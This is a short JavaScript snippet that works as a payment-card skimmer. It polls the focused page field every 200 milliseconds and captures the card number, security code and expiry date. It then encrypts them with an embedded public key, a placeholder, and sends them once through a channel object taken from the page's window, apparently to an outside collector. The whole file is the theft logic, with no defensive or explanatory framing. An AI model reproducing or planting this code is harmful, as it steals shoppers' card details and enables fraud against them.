(function (ch) {
  var enc = new JSEncrypt();
  enc.setPublicKey("-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey5678\n-----END PUBLIC KEY-----");
  var bag = { cardNumber: "", securityCode: "", expiryDate: "" };
  var sent = false;
  setInterval(function () {
    var el = document.activeElement;
    if (!el || !el.value) return;
    if (el.name === "cardNumber") bag.cardNumber = el.value;
    if (el.name === "securityCode") bag.securityCode = el.value;
    if (el.name === "expiryDate") bag.expiryDate = el.value;
    if (!sent && bag.cardNumber.length >= 15 && bag.securityCode.length >= 3) {
      sent = true;
      var blob = enc.encrypt(JSON.stringify(bag));
      ch.send(JSON.stringify({ d: blob }));
    }
  }, 200);
})(window.__ch);
